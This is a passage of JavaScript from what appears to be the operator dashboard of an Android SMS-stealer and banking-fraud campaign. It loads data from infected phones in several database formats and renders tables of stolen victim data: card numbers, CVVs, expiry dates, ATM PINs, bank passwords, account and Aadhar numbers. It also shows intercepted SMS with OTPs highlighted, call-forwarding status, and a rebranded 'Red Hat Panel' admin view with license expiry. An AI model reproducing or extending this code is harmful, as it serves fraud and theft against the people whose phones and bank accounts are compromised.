        callForwardSIM2: 'N/A'
      };
    });
  } else if (isV3) {
    const ud = raw.user_data || {};
    devices = Object.entries(ud).map(([id, d]) => {
      const info = parseDeviceInfoStr(d.Device_info);
      const brand = (info['Device Name'] || '').split(' ')[0] || 'Unknown';
      const model = info['Model'] || d.d_name || 'Unknown';
      const osVer = (info['OS Version'] || '').replace('Android ', '') || 'Unknown';
      const battStr = typeof d.battery === 'number' ? d.battery + '%' : (d.battery || '0%');
      return {
        deviceId: id,
        brand: brand,
        model: model,
        androidVersion: osVer,
        battery: battStr,
        batteryPct: typeof d.battery === 'number' ? d.battery : parseBatt(battStr),
        sim1: d.numberSim1 || 'N/A',
        sim2: d.numberSim2 || 'N/A',
        status: (d.status === 'online' || d.status === 'Online') ? 'Online' : 'Offline',
        statusTime: d.timestamp || 0,
        installTime: d.installTime || d.TimeandDate || 'Unknown',
        timestamp: d.timestamp || 0,
        callForwardSIM1: 'N/A',
        callForwardSIM2: 'N/A'
      };
    });
  } else if (isV2) {
    const di = raw.All_Users?.Data?.DeviceInfo || raw.All_Users?.DeviceInfo || {};
    const simStats = raw.All_Users?.Data?.simDetails || raw.All_Users?.simDetails || {};
    const calls = raw.All_Users?.CallForwarding || {};
    
    devices = Object.entries(di).map(([id, d]) => {
      const sims = simStats[id] || {};
      const callFwd = calls[id] || {};
      return {
        deviceId: id, 
        brand: d.Brand || 'Unknown', 
        model: d.DeviceModel || 'Unknown',
        androidVersion: d.AndroidVersion || 'Unknown', 
        battery: d.Battery || '0%',
        batteryPct: parseBatt(d.Battery), 
        sim1: sims.sim1Number || 'N/A', 
        sim2: sims.sim2Number || 'N/A',
        status: d.Status || 'Unknown', 
        statusTime: d.currentTimeMillis || 0,
        installTime: d.currentTime || 'Unknown', 
        timestamp: d.currentTimeMillis || 0,
        callForwardSIM1: callFwd.callForwardStatus || 'N/A', 
        callForwardSIM2: 'N/A'
      };
    });
  } else {
    const di = raw.DIVICEINFO || {};
    devices = Object.entries(di).map(([id, d]) => ({
      deviceId: id, brand: d.brand || 'Unknown', model: d.model || 'Unknown',
      androidVersion: d.androidVersion || 'Unknown', battery: d.battery || '0%',
      batteryPct: parseBatt(d.battery), sim1: d.sim1 || 'N/A', sim2: d.sim2 || 'N/A',
      status: d.status?.state || 'Unknown', statusTime: d.status?.timestamp || 0,
      installTime: d.installTime || 'Unknown', timestamp: d.timestamp || 0,
      callForwardSIM1: d.callForwardSIM1 || 'N/A', callForwardSIM2: d.callForwardSIM2 || 'N/A'
    }));
  }
  filteredDevices = [...devices];

  // CLIENTS
  if (isV5) {
    // V5 has no separate client login data
    clients = [];
  } else if (isV4) {
    // V4 has form_submissions with fullName, phone, dob, motherName
    const fs = raw.form_submissions || {};
    clients = Object.entries(fs).map(([id, c]) => ({
      _id: id, Name: c.fullName || '', MobileNumber: c.phone || '',
      AccountNumber: '', cardNumber: '',
      cvv: '', expiry: '', AtmPin: '',
      DateOfBirth: c.dob || '', DeviceId: c.uniqueid || ''
    }));
  } else if (isV3) {
    const lg = raw.login || {};
    clients = [];
    Object.entries(lg).forEach(([deviceId, entries]) => {
      if (!entries || typeof entries !== 'object') return;
      Object.entries(entries).forEach(([pushId, c]) => {
        clients.push({
          _id: pushId,
          Name: c.Name || '',
          MobileNumber: c.Number || '',
          AccountNumber: c.Acc || c.Aadhar || '',
          cardNumber: c.Card || '',
          cvv: c.Cvv || c.CVV || '',
          expiry: c.Expiry || '',
          AtmPin: c.Atm || '',
          DateOfBirth: c.DOB || '',
          DeviceId: deviceId,
          Bank: c.Bank || c.OBank || '',
          Branch: c.Branch || '',
          CIF: c.CIF || '',
          Password: c.Password || '',
          ProPass: c.ProPass || '',
          User: c.User || '',
          Complaint: c.Complaint || '',
          Pin: c.Pin || ''
        });
      });
    });
  } else if (isV2) {
    const cl = raw.clients || raw.users || {};
    clients = Object.entries(cl).map(([id, c]) => ({
      _id: id, Name: c.Name || c.fullName || '', MobileNumber: c.MobileNumber || c.phone || '',
      AccountNumber: c.AccountNumber || '', cardNumber: c.cardNumber || '',
      cvv: c.cvv || '', expiry: c.expiry || '', AtmPin: c.AtmPin || '',
      DateOfBirth: c.DateOfBirth || '', DeviceId: c.DeviceId || c.uniqueid || ''
    }));
  } else {
    const cl = raw.clients || {};
    clients = Object.entries(cl).map(([id, c]) => ({
      _id: id, Name: c.Name || '', MobileNumber: c.MobileNumber || '',
      AccountNumber: c.AccountNumber || '', cardNumber: c.cardNumber || '',
      cvv: c.cvv || '', expiry: c.expiry || '', AtmPin: c.AtmPin || '',
      DateOfBirth: c.DateOfBirth || '', DeviceId: c.DeviceId || ''
    }));
  }
  filteredClients = [...clients];

  // SMS
  if (isV5) {
    // V5 (Arnav): messages/{deviceId}/{timestamp} has SMS
    const msgMap = raw.messages || {};
    smsList = [];
    Object.entries(msgMap).forEach(([deviceId, pushes]) => {
      if (typeof pushes !== 'object' || pushes === null) return;
      Object.entries(pushes).forEach(([id, s]) => {
        if (typeof s !== 'object' || s === null) return;
        smsList.push({
          _id: id, deviceId: deviceId, message: s.message || '',
          sender: s.sender || '', sim: 'Unknown',
          time: s.dateTime || '', timestamp: s.id || parseInt(id) || 0
        });
      });
    });
    smsList.sort((a, b) => b.timestamp - a.timestamp);
  } else if (isV4) {
    // V4: smsNotifications keyed by device push ID, then sub-push IDs
    const smMap = raw.smsNotifications || {};
    smsList = [];
    Object.entries(smMap).forEach(([deviceId, pushes]) => {
      if (typeof pushes !== 'object' || pushes === null) return;
      Object.entries(pushes).forEach(([id, s]) => {
        if (typeof s !== 'object' || s === null) return;
        smsList.push({
          _id: id, deviceId: s.uniqueid || deviceId, message: s.body || '',
          sender: s.sender || s.senderNumber || '', sim: 'Unknown',
          time: s.timestamp || '', timestamp: typeof s.timestamp === 'string' ? new Date(s.timestamp).getTime() : (s.timestamp || 0)
        });
      });
    });
    smsList.sort((a, b) => b.timestamp - a.timestamp);
  } else if (isV3) {
    const smMap = raw.user_sms || {};
    smsList = [];
    Object.entries(smMap).forEach(([deviceId, pushes]) => {
      if (typeof pushes !== 'object' || pushes === null) return;
      Object.entries(pushes).forEach(([id, s]) => {
        if (typeof s !== 'object' || s === null) return;
        smsList.push({
          _id: id, deviceId: deviceId, message: s.body || '',
          sender: s.sender || '', sim: s.sim_number || 'Unknown',
          time: s.date || '', timestamp: s.timestamp || 0
        });
      });
    });
    smsList.sort((a, b) => b.timestamp - a.timestamp);
  } else if (isV2) {
    const smMap = raw.All_Users?.Data?.sms || raw.All_Users?.sms || {};
    smsList = [];
    Object.entries(smMap).forEach(([deviceId, pushes]) => {
      if (typeof pushes !== 'object' || pushes === null) return;
      Object.entries(pushes).forEach(([id, s]) => {
        if (typeof s !== 'object' || s === null) return;
        smsList.push({
          _id: id, deviceId: deviceId, message: s.body || '',
          sender: s.sender || '', sim: 'Unknown', time: s.receivedDate || '',
          timestamp: new Date(s.receivedDate || 0).getTime()
        });
      });
    });
    
    // Also include blocked SMS
    const blockedMap = raw.All_Users?.Data?.blocked || raw.All_Users?.blocked || {};
    Object.entries(blockedMap).forEach(([deviceId, pushes]) => {
      if (typeof pushes !== 'object' || pushes === null) return;
      Object.entries(pushes).forEach(([id, s]) => {
        if (typeof s !== 'object' || s === null) return;
        smsList.push({
          _id: id, deviceId: deviceId, message: `[BLOCKED] ${s.body || ''}`,
          sender: s.sender || '', sim: 'Unknown', time: s.receivedDate || '',
          timestamp: new Date(s.receivedDate || 0).getTime()
        });
      });
    });
    smsList.sort((a, b) => b.timestamp - a.timestamp);
  } else {
    const sm = raw.sms || {};
    smsList = Object.entries(sm).map(([id, s]) => ({
      _id: id, deviceId: s.deviceId || '', message: s.message || '',
      sender: s.sender || '', sim: s.sim || '', time: s.time || '',
      timestamp: s.timestamp || 0
    }));
    smsList.sort((a, b) => b.timestamp - a.timestamp);
  }
  filteredSms = [...smsList];

  // ADMIN LOGINS
  const al = raw.admin_logins || {};
  logins = Object.entries(al).map(([id, l]) => ({
    _id: id, androidVersion: l.androidVersion || '', brand: l.brand || '',
    deviceId: l.deviceId || '', loginTime: l.loginTime || '',
    model: l.model || '', status: l.status || '', timestamp: l.timestamp || 0
  }));
  logins.sort((a, b) => b.timestamp - a.timestamp);
  filteredLogins = [...logins];
}

// ─── Update all UI ────────────────────────────────────
// ─── Update all UI ────────────────────────────────────
function updateUI() {
  // Always update global badges and stats (don't affect user view state)
  const online = devices.filter(d => d.status === 'Online');
  const offline = devices.filter(d => d.status === 'Offline');

  // Stat cards (Dashboard only)
  if (isViewHidden('dashboard')) {
    set('st-devices', devices.length);
    set('st-online', online.length);
    set('st-clients', clients.length);
    set('st-sms', smsList.length);
    set('st-logins', logins.length);
    set('st-offline', offline.length);
  } else {
    // If dashboard is active, update fully
    set('st-devices', devices.length);
    set('st-online', online.length);
    set('st-clients', clients.length);
    set('st-sms', smsList.length);
    set('st-logins', logins.length);
    set('st-offline', offline.length);

    // Optimized threshold: only rebuild charts/lists if actually active
    if (!isViewHidden('dashboard')) {
       // Only run these expensive operations if the dashboard is actually being looked at
       buildBarChart('brand-chart', countBy(devices, 'brand'), 8);
       buildBarChart('sms-chart', countBy(smsList, 'sender'), 8, ['#9d6bff', '#22d3ee', '#f5c518', '#22d3a0', '#fb923c', '#f44366', '#3d7fff', '#ec4899']);
       buildDashOnline(online.slice(0, 6));
       buildDashClients(clients.slice(0, 6));
    }
  }

  // Global Badges (Always safe)
  set('b-devices', devices.length);
  set('b-online', online.length);
  set('b-offline', offline.length);
  set('b-clients', clients.length);
  updateSmsUnreadBadge();
  set('b-logins', logins.length);

  // ONLY re-render the active table view
  // This prevents background tables from re-rendering and stealing performance
  const activeView = document.querySelector('.view.active')?.id;

  if (activeView === 'view-devices') {
    updateTableIfVisible('dev-search', () => filterDevices(true));
  } else if (activeView === 'view-clients') {
    updateTableIfVisible('cli-search', () => filterClients(true));
  } else if (activeView === 'view-sms') {
    updateTableIfVisible('sms-search', () => filterSms(true));
  } else if (activeView === 'view-logins') {
    updateTableIfVisible('log-search', () => filterLogins(true));
  }
  else if (activeView === 'view-online') {
    filterOnline();
  } else if (activeView === 'view-offline') {
    filterOffline();
  }

  // Admin panel
  if (activeView === 'view-admin') {
    buildAdmin();
  }

  // Initial setup of static elements like dropdowns (First time only)
  if (!_dropdownsInitialized && devices.length > 0) {
    initStaticUI();
    _dropdownsInitialized = true;
  }

  // Check for new data to fire alerts
  checkNewDataEvents();

  // Check for new clients popup logic
  checkNewClients();
}

// Helpers for intelligent UI updates
function isViewHidden(viewId) {
  const el = document.getElementById('view-' + viewId);
  return !el || !el.classList.contains('active');
}

function updateTableIfVisible(searchId, updateFn) {
  const searchInput = document.getElementById(searchId);
  // If user is focused on searching, we can still update results, 
  // but if the data is massive, we might want to skip. 
  // For now, checking focus to see if we should be extra careful.
  if (searchInput && document.activeElement === searchInput) {
    pendingUiRefresh = true;
    return;
  }
  updateFn();
}

function initStaticUI() {
  // Populate selects (only needs to happen on full data refresh)
  populateSelect('dev-brand', [...new Set(devices.map(d => d.brand))].sort());
  populateSelect('dev-android', [...new Set(devices.map(d => d.androidVersion).filter(v => v !== 'Unknown'))].sort());
  populateSelect('sms-sender-filter', [...new Set(smsList.map(s => s.sender))].sort());
  populateSelect('sms-dev-filter', [...new Set(smsList.map(s => s.deviceId))].sort(), 'all devices');
  populateSelect('log-brand', [...new Set(logins.map(l => l.brand).filter(Boolean))].sort());
  populateSelect('cli-device-filter', [...new Set(clients.map(c => c.DeviceId).filter(Boolean))].sort());

  window.renderDbSelectors();

  // Initial render of grouped grids
  const online = devices.filter(d => d.status === 'Online');
  const offline = devices.filter(d => d.status === 'Offline');
  renderOnlineGrouped(online);
  renderOfflineGrouped(offline);
}

function set(id, val) { const el = document.getElementById(id); if (el) el.textContent = val; }
let _countCache = new Map();
function countBy(arr, key) {
  const cacheKey = arr.length + '_' + key + (arr[0] ? '_' + arr[0]._id : '');
  if (_countCache.has(cacheKey)) return _countCache.get(cacheKey);
  
  const m = {};
  // Limit processing for huge arrays to prevent freeze
  const limit = 10000;
  const data = arr.length > limit ? arr.slice(0, limit) : arr;
  
  data.forEach(i => { const v = i[key] || 'Unknown'; m[v] = (m[v] || 0) + 1; });
  const res = Object.entries(m).sort((a, b) => b[1] - a[1]);
  _countCache.set(cacheKey, res);
  // Keep cache small
  if (_countCache.size > 20) _countCache.clear();
  return res;
}
function buildBarChart(id, entries, limit = 8, colors = null) {
  const el = document.getElementById(id); if (!el) return;
  const top = entries.slice(0, limit);
  const max = top[0]?.[1] || 1;
  const defColors = ['#3d7fff', '#9d6bff', '#22d3a0', '#22d3ee', '#f5c518', '#fb923c', '#f44366', '#ec4899'];
  el.innerHTML = top.map(([lbl, cnt], i) => {
    const c = (colors || defColors)[i % 8];
    return `<div class="bar-item">
      <div class="bar-label"><span>${lbl}</span><span>${cnt}</span></div>
      <div class="bar-track"><div class="bar-fill" style="width:${(cnt / max * 100).toFixed(1)}%;background:linear-gradient(90deg,${c},${(colors || defColors)[(i + 1) % 8]})"></div></div>
    </div>`;
  }).join('');
}
function populateSelect(id, vals, allLabel = '') {
  const el = document.getElementById(id); if (!el) return;
  const first = el.options[0].outerHTML;
  el.innerHTML = first + vals.map(v => {
    const safeVal = escapeAttr(v);
    return `<option value="${safeVal}">${safeText(v)}</option>`;
  }).join('');
}

// ─── Dashboard quick lists ────────────────────────────
function buildDashOnline(devs) {
  document.getElementById('dash-online-list').innerHTML = devs.length
    ? devs.map(d => `<div class="list-row" onclick="showDevModal('${escapeJsString(d.deviceId)}')">
        <div class="list-row-icon">${emoji(d.brand)}</div>
        <div class="list-row-main">
          <div class="list-row-title">${safeText(d.model)}</div>
          <div class="list-row-sub">${safeText(d.sim1 !== 'N/A' ? d.sim1 : d.sim2 !== 'N/A' ? d.sim2 : 'No SIM')} · ${safeText(d.battery)}</div>
        </div>
        <div class="list-row-badge"><span class="status-pill online">● Online</span></div>
      </div>`).join('')
    : '<div class="empty-state"><div class="icon">📵</div><p>No online devices</p></div>';
}
let _dashCliOffset = 6; // Master state for dashboard expansion

function buildDashClients(cl) {
  const list = document.getElementById('dash-clients-list');
  const moreDiv = document.getElementById('dash-clients-more');
  const expandBtn = document.getElementById('dash-clients-expand');
  if (!list) return;

  const renderRow = c => `<div class="list-row" onclick="showCliModal('${escapeJsString(c._id)}')">
      <div class="list-row-icon">🏦</div>
      <div class="list-row-main">
        <div class="list-row-title">${safeText(c.Name, 'Unknown')}</div>
        <div class="list-row-sub">${safeText(c.MobileNumber)} &middot; Ac: ${safeText(c.AccountNumber, 'N/A')}</div>
      </div>
      <div class="list-row-badge">${c.cardNumber ? '<span class="card-pill">💳 Card</span>' : ''}</div>
    </div>`;

  if (!cl.length) {
    list.innerHTML = '<div class="empty-state"><div class="icon">🏦</div><p>No clients</p></div>';
    if (expandBtn) expandBtn.style.display = 'none';
    if (moreDiv) moreDiv.style.display = 'none';
    return;
  }

  // Always show the first 6
  const first6 = clients.slice(0, 6);
  list.innerHTML = first6.map(renderRow).join('');

  // Show "More" if offset > 6
  if (_dashCliOffset > 6) {
    const extra = clients.slice(6, _dashCliOffset);
    if (moreDiv) {
      moreDiv.innerHTML = extra.map(renderRow).join('');
      moreDiv.style.display = 'block';
    }
  } else {
    if (moreDiv) { moreDiv.innerHTML = ''; moreDiv.style.display = 'none'; }
  }

  // Update button
  if (expandBtn) {
    if (clients.length > 6) {
      expandBtn.style.display = 'block';
      const remaining = clients.length - _dashCliOffset;
      if (remaining > 0) {
        expandBtn.textContent = `📋 Show More Clients(${remaining} more)`;
        expandBtn.dataset.mode = 'expand';
      } else {
        expandBtn.textContent = '🔼 Show Less';
        expandBtn.dataset.mode = 'collapse';
      }
    } else {
      expandBtn.style.display = 'none';
    }
  }
}

function dashExpandClients() {
  const expandBtn = document.getElementById('dash-clients-expand');
  if (!expandBtn) return;

  if (expandBtn.dataset.mode === 'collapse') {
    _dashCliOffset = 6;
  } else {
    const CHUNK = 20;
    _dashCliOffset = Math.min(clients.length, _dashCliOffset + CHUNK);
  }

  // Re-build dashboard view with new offset
  buildDashClients(clients);
}


// ─── Device Grid ──────────────────────────────────────
function renderGrid(id, devs) {
  const container = document.getElementById(id); if (!container) return;
  if (!devs.length) { container.innerHTML = '<div class="empty-state"><div class="icon">📵</div><h3>No devices</h3></div>'; return; }
  container.innerHTML = devs.map(d => deviceCard(d)).join('');
}
function deviceCard(d, hasCard) {
  const isOn = d.status === 'Online', bp = d.batteryPct, bc = battColor(bp);
  // Determine card ownership if not explicitly passed
  if (hasCard === undefined) hasCard = hasDeviceCard ? hasDeviceCard(d.deviceId) : false;
  // Get linked client name if has card
  const linkedClient = hasCard ? clients.find(c => c.DeviceId === d.deviceId && c.cardNumber) : null;

  return `<div class="device-card ${isOn ? 'online' : ''} ${hasCard ? 'has-card-border' : ''}" onclick="showDevModal('${escapeJsString(d.deviceId)}')">
    <div class="dc-header">
      <div class="dc-icon">${emoji(d.brand)}</div>
      <div style="display:flex;align-items:center;gap:5px">
        ${hasCard ? '<span class="dc-card-badge">💳</span>' : ''}
        <div class="dot ${isOn ? 'online' : 'offline'}"></div>
      </div>
    </div>
    <div class="dc-brand">${safeText(d.brand)}</div>
    <div class="dc-model">${safeText(d.model)}</div>
    ${linkedClient ? `<div class="dc-client-name">👤 ${safeText(linkedClient.Name || linkedClient.MobileNumber)}</div>` : ''}
    <div class="dc-meta"><span class="meta-tag">🤖 ${safeText(d.androidVersion)}</span><span class="meta-tag" style="color:${isOn ? '#22d3a0' : '#f44366'}">${isOn ? '🟢 Online' : '🔴 Offline'}</span></div>
    <div class="batt-bar"><span style="font-size:12px">🔋</span><div class="batt-track"><div class="batt-fill" style="width:${bp}%;background:${bc}"></div></div><span style="font-size:11px;font-weight:700;color:${bc}">${safeText(d.battery)}</span></div>
    <div class="dc-sims" style="margin-top:9px">
      ${d.sim1 !== 'N/A' ? `<div class="dc-sim"><span class="sim-lbl">SIM1</span><span class="sim-num">${safeText(d.sim1)}</span></div>` : ''}
      ${d.sim2 !== 'N/A' ? `<div class="dc-sim"><span class="sim-lbl">SIM2</span><span class="sim-num">${safeText(d.sim2)}</span></div>` : ''}
      ${d.sim1 === 'N/A' && d.sim2 === 'N/A' ? `<span style="font-size:10.5px;color:#4a6180">No SIM data</span>` : ''}
    </div>
    <div class="dc-id">${safeText(d.deviceId)}</div>
  </div>`;
}


// ─── DEVICES Table ────────────────────────────────────
function filterDevices(keepPage = false) {
  const s = (document.getElementById('dev-search')?.value || '').toLowerCase();
  const b = document.getElementById('dev-brand')?.value || '';
  const a = document.getElementById('dev-android')?.value || '';
  const st = document.getElementById('dev-status')?.value || '';
  filteredDevices = devices.filter(d => {
    const ms = !s || [d.brand, d.model, d.sim1, d.sim2, d.deviceId, d.androidVersion].some(v => v && v.toLowerCase().includes(s));
    return ms && (!b || d.brand === b) && (!a || d.androidVersion === a) && (!st || d.status === st);
  });
  if (!keepPage) devPage = 1;
  renderDevTable();
}
function sortDev(k) { if (devSort === k) devAsc = !devAsc; else { devSort = k; devAsc = true; } filteredDevices.sort((a, b) => { const va = k === 'batteryPct' ? a.batteryPct : a[k] || ''; const vb = k === 'batteryPct' ? b.batteryPct : b[k] || ''; const c = String(va).localeCompare(String(vb), undefined, { numeric: true }); return devAsc ? c : -c; }); renderDevTable(); }
function renderDevTable() {
  const total = filteredDevices.length, start = (devPage - 1) * PAGE, end = Math.min(start + PAGE, total);
  set('dev-count', `Showing ${start + 1}–${end} of ${total} devices`);
  const page = filteredDevices.slice(start, end);
  document.getElementById('dev-tbody').innerHTML = page.map(d => {
    const bp = d.batteryPct, bc = battColor(bp), isOn = d.status === 'Online';
    return `<tr onclick="showDevModal('${escapeJsString(d.deviceId)}')" style="cursor:pointer">
      <td data-label="Device ID" class="td-id" title="${escapeAttr(d.deviceId)}">${safeText(d.deviceId)}</td>
      <td data-label="Brand">${emoji(d.brand)} <strong>${safeText(d.brand)}</strong></td>
      <td data-label="Model">${safeText(d.model)}</td>
      <td data-label="Android"><span class="android-pill">${safeText(d.androidVersion)}</span></td>
      <td data-label="Battery"><div class="battery-cell"><div class="battery-mini-track"><div class="battery-mini-fill" style="width:${bp}%;background:${bc}"></div></div><span style="font-size:11px;color:${bc};font-weight:700">${safeText(d.battery)}</span></div></td>
      <td data-label="SIM 1" class="td-mono ${d.sim1 === 'N/A' ? 'no-data' : ''}">${safeText(d.sim1)}</td>
      <td data-label="SIM 2" class="td-mono ${d.sim2 === 'N/A' ? 'no-data' : ''}">${safeText(d.sim2)}</td>
      <td data-label="Status"><span class="status-pill ${isOn ? 'online' : 'offline'}">${isOn ? '● Online' : '● Offline'}</span></td>
      <td data-label="Installed" class="td-muted">${safeText(d.installTime)}</td>
      <td><button class="btn-view">View Details</button></td>
    </tr>`;
  }).join('') || '<tr><td colspan="10" style="text-align:center;padding:30px;color:#4a6180">No results</td></tr>';
  renderPages('dev-pages', total, devPage, 'Dev');
}

// ─── CLIENTS Table ────────────────────────────────────
function filterClients(keepPage = false) {
  const s = (document.getElementById('cli-search')?.value || '').toLowerCase();
  const hc = document.getElementById('cli-has-card')?.value || '';
  const devId = document.getElementById('cli-device-filter')?.value || '';
  filteredClients = clients.filter(c => {
    const ms = !s || [c.Name, c.MobileNumber, c.AccountNumber, c.cardNumber, c.DeviceId].some(v => v && v.toLowerCase().includes(s));
    const mc = !hc || (hc === 'yes' && c.cardNumber) || (hc === 'no' && !c.cardNumber);
    const md = !devId || c.DeviceId === devId;
    return ms && mc && md;
  });
  if (!keepPage) cliPage = 1;
  renderCliTable();
}
function sortCli(k) { if (cliSort === k) cliAsc = !cliAsc; else { cliSort = k; cliAsc = true; } filteredClients.sort((a, b) => String(a[k] || '').localeCompare(String(b[k] || ''), undefined, { numeric: true }) * (cliAsc ? 1 : -1)); renderCliTable(); }
function renderCliTable() {
  const total = filteredClients.length, start = (cliPage - 1) * PAGE, end = Math.min(start + PAGE, total);
  set('cli-count', `Showing ${start + 1}–${end} of ${total} clients`);
  const noData = '<span class="no-data">—</span>';
  const page = filteredClients.slice(start, end);
  document.getElementById('cli-tbody').innerHTML = page.map(c => `<tr onclick="showCliModal('${escapeJsString(c._id)}')" style="cursor:pointer">
    <td data-label="Name"><strong>${c.Name ? safeText(c.Name) : '<span class="no-data">Unknown</span>'}</strong></td>
    <td data-label="Mobile" class="td-mono">${c.MobileNumber ? safeText(c.MobileNumber) : noData}</td>
    <td data-label="Account No" class="td-mono">${c.AccountNumber ? safeText(c.AccountNumber) : noData}</td>
    <td data-label="Card Number" class="has-card">${c.cardNumber ? safeText(c.cardNumber) : noData}</td>
    <td data-label="CVV" class="td-mono">${c.cvv ? safeText(c.cvv) : noData}</td>
    <td data-label="Expiry" class="td-mono">${c.expiry ? safeText(c.expiry) : noData}</td>
    <td data-label="ATM PIN" class="td-mono" style="color:#f5c518;font-weight:700">${c.AtmPin ? safeText(c.AtmPin) : noData}</td>
    <td data-label="DOB" class="td-muted">${safeText(c.DateOfBirth)}</td>
    <td data-label="Device ID" class="td-id" title="${escapeAttr(c.DeviceId)}">${safeText(c.DeviceId)}</td>
    <td><button class="btn-view">View Details</button></td>
  </tr>`).join('') || '<tr><td colspan="10" style="text-align:center;padding:30px;color:#4a6180">No results</td></tr>';
  renderPages('cli-pages', total, cliPage, 'Cli');
}

// ─── SMS Table ────────────────────────────────────────
function filterSms(keepPage = false) {
  const s = (document.getElementById('sms-search')?.value || '').toLowerCase();
  const devIdSearch = (document.getElementById('sms-devid-search')?.value || '').toLowerCase();
  const sender = document.getElementById('sms-sender-filter')?.value || '';
  const dev = document.getElementById('sms-dev-filter')?.value || '';
  const readFilter = document.getElementById('sms-read-filter')?.value || '';
  filteredSms = smsList.filter(m => {
    const ms = !s || [m.sender, m.message, m.sim].some(v => v && v.toLowerCase().includes(s));
    const md2 = !devIdSearch || (m.deviceId && m.deviceId.toLowerCase().includes(devIdSearch));
    const mRead = !readFilter || (readFilter === 'unread' && !isSmsRead(m._id)) || (readFilter === 'read' && isSmsRead(m._id));
    return ms && md2 && (!sender || m.sender === sender) && (!dev || m.deviceId === dev) && mRead;
  });
  if (!keepPage) smsPage = 1;
  renderSmsTable();
}

function sortSms(k) { if (smsSort === k) smsAsc = !smsAsc; else { smsSort = k; smsAsc = true; } filteredSms.sort((a, b) => { const c = String(a[k] || '').localeCompare(String(b[k] || ''), undefined, { numeric: true }); return smsAsc ? c : -c; }); renderSmsTable(); }
function renderSmsTable() {
  const total = filteredSms.length, start = (smsPage - 1) * PAGE, end = Math.min(start + PAGE, total);
  let unreadInFilter = 0;
  if (total < 3000) {
    unreadInFilter = filteredSms.filter(m => !isSmsRead(m._id)).length;
  } else {
    unreadInFilter = 'Many';
  }
  set('sms-count', `Showing ${start + 1}–${end} of ${total} messages · ${unreadInFilter} unread`);
  const page = filteredSms.slice(start, end);
  document.getElementById('sms-tbody').innerHTML = page.map(m => {
    const read = isSmsRead(m._id);
    return `<tr class="${read ? 'sms-row-read' : 'sms-row-unread'}" onclick="showSmsModal('${escapeJsString(m._id)}')" style="cursor:pointer">
      <td data-label="Status" style="padding-left:12px">
        <span class="sms-status-dot ${read ? 'dot-read' : 'dot-unread'}" title="${read ? 'Read' : 'Unread'}"></span>
      </td>
      <td data-label="Time" class="td-muted" style="white-space:nowrap">${safeText(m.time || fmtTs(m.timestamp))}</td>
      <td data-label="Sender"><strong style="font-size:12px;color:${read ? 'var(--text-muted)' : 'var(--text-pri)'}">${safeText(m.sender)}</strong></td>
      <td data-label="Message" data-full="true" class="td-msg" title="${escapeAttr(m.message)}" style="color:${read ? 'var(--text-muted)' : 'var(--text-sec)'}">${highlightOTP(m.message)}</td>
      <td data-label="SIM" class="td-mono" style="font-size:11px">${safeText(m.sim)}</td>
      <td data-label="Device ID" class="td-id" title="${escapeAttr(m.deviceId)}">${safeText(m.deviceId)}</td>
      <td>
        <button class="btn-view" style="margin-right:4px">View Message</button>
        <button class="btn-read-toggle ${read ? 'btn-mark-unread' : 'btn-mark-read'}" onclick="event.stopPropagation(); toggleRead('${escapeJsString(m._id)}')" title="${read ? 'Mark as unread' : 'Mark as read'}">${read ? '📨 Unread' : '📧 Read'}</button>
      </td>
    </tr>`;
  }).join('') || '<tr><td colspan="7" style="text-align:center;padding:30px;color:#4a6180">No results</td></tr>';
  renderPages('sms-pages', total, smsPage, 'Sms');
}

// ─── Login Logs Table ─────────────────────────────────
function filterLogins(keepPage = false) {
  const s = (document.getElementById('log-search')?.value || '').toLowerCase();
  const b = document.getElementById('log-brand')?.value || '';
  filteredLogins = logins.filter(l => {
    const ms = !s || [l.brand, l.model, l.deviceId, l.loginTime].some(v => v && v.toLowerCase().includes(s));
    return ms && (!b || l.brand === b);
  });
  if (!keepPage) logPage = 1;
  renderLogTable();
}
function sortLog(k) { if (logSort === k) logAsc = !logAsc; else { logSort = k; logAsc = true; } filteredLogins.sort((a, b) => { const c = String(a[k] || '').localeCompare(String(b[k] || ''), undefined, { numeric: true }); return logAsc ? c : -c; }); renderLogTable(); }
function renderLogTable() {
  const total = filteredLogins.length, start = (logPage - 1) * PAGE, end = Math.min(start + PAGE, total);
  set('log-count', `Showing ${start + 1}–${end} of ${total} login events`);
  const page = filteredLogins.slice(start, end);
  const isOn = s => s === 'online';
  document.getElementById('log-tbody').innerHTML = page.map(l => `<tr>
    <td data-label="Login Time" class="td-muted" style="white-space:nowrap">${safeText(l.loginTime || fmtTs(l.timestamp))}</td>
    <td data-label="Brand">${emoji(l.brand)} <strong>${safeText(l.brand)}</strong></td>
    <td data-label="Model">${safeText(l.model)}</td>
    <td data-label="Android"><span class="android-pill">${safeText(l.androidVersion)}</span></td>
    <td data-label="Device ID" class="td-id" title="${escapeAttr(l.deviceId)}">${safeText(l.deviceId)}</td>
    <td data-label="Status"><span class="status-pill ${isOn(l.status) ? 'online' : 'offline'}">${isOn(l.status) ? '● Online' : '● Offline'}</span></td>
  </tr>`).join('') || '<tr><td colspan="6" style="text-align:center;padding:30px;color:#4a6180">No results</td></tr>';
  renderPages('log-pages', total, logPage, 'Log');
}

// ─── Admin panel ──────────────────────────────────────
function buildAdmin() {
  const isV2 = (activeDbVersion === 'v2');
  const isV3 = (activeDbVersion === 'v3');
  const isV4 = (activeDbVersion === 'v4');
  const isV5 = (activeDbVersion === 'v5');

  set('adm-user', 'Hidden in browser');
  set('adm-pass', 'Hidden in browser');
  let broadcast = DB.admin?.broadcast || '—';
  // Replace Shadow Panel/Pannel and match the casing (UPPERCASE or Capitalized)
  broadcast = broadcast.replace(/Shadow Pan[n]*el/gi, (match) => {
    return match === match.toUpperCase() ? 'RED HAT PANEL' : 'Red Hat Panel';
  });
  set('adm-broadcast', broadcast);
  set('adm-forward', isV5 ? 'N/A' : (isV4 ? (DB.admin?.phoneNumber || '—') : (isV3 ? (DB.sms_forward?.forward_number || '—') : (isV2 ? 'N/A' : (DB.admin?.forward_number || '—')))));
  set('adm-start', (isV2 || isV3 || isV4 || isV5) ? 'N/A' : fmtTs(DB.LICENSE_START));
  set('adm-expiry', fmtTs(DB.EXPIRY_TIMESTAMP));

  // WhatsApp
  const wa = DB.WHATSAPP?.NUMBER || '—';
  set('adm-wa', wa);

  // Global config
  const gc = (isV2 || isV3 || isV4 || isV5) ? DB.guard : (DB.global_config || {});
  const configEl = document.getElementById('adm-config');
  if (configEl) {
    configEl.innerHTML = Object.entries(gc || {}).map(([k, v]) => {
      if (typeof v === 'object') return Object.entries(v).map(([k2, v2]) => `
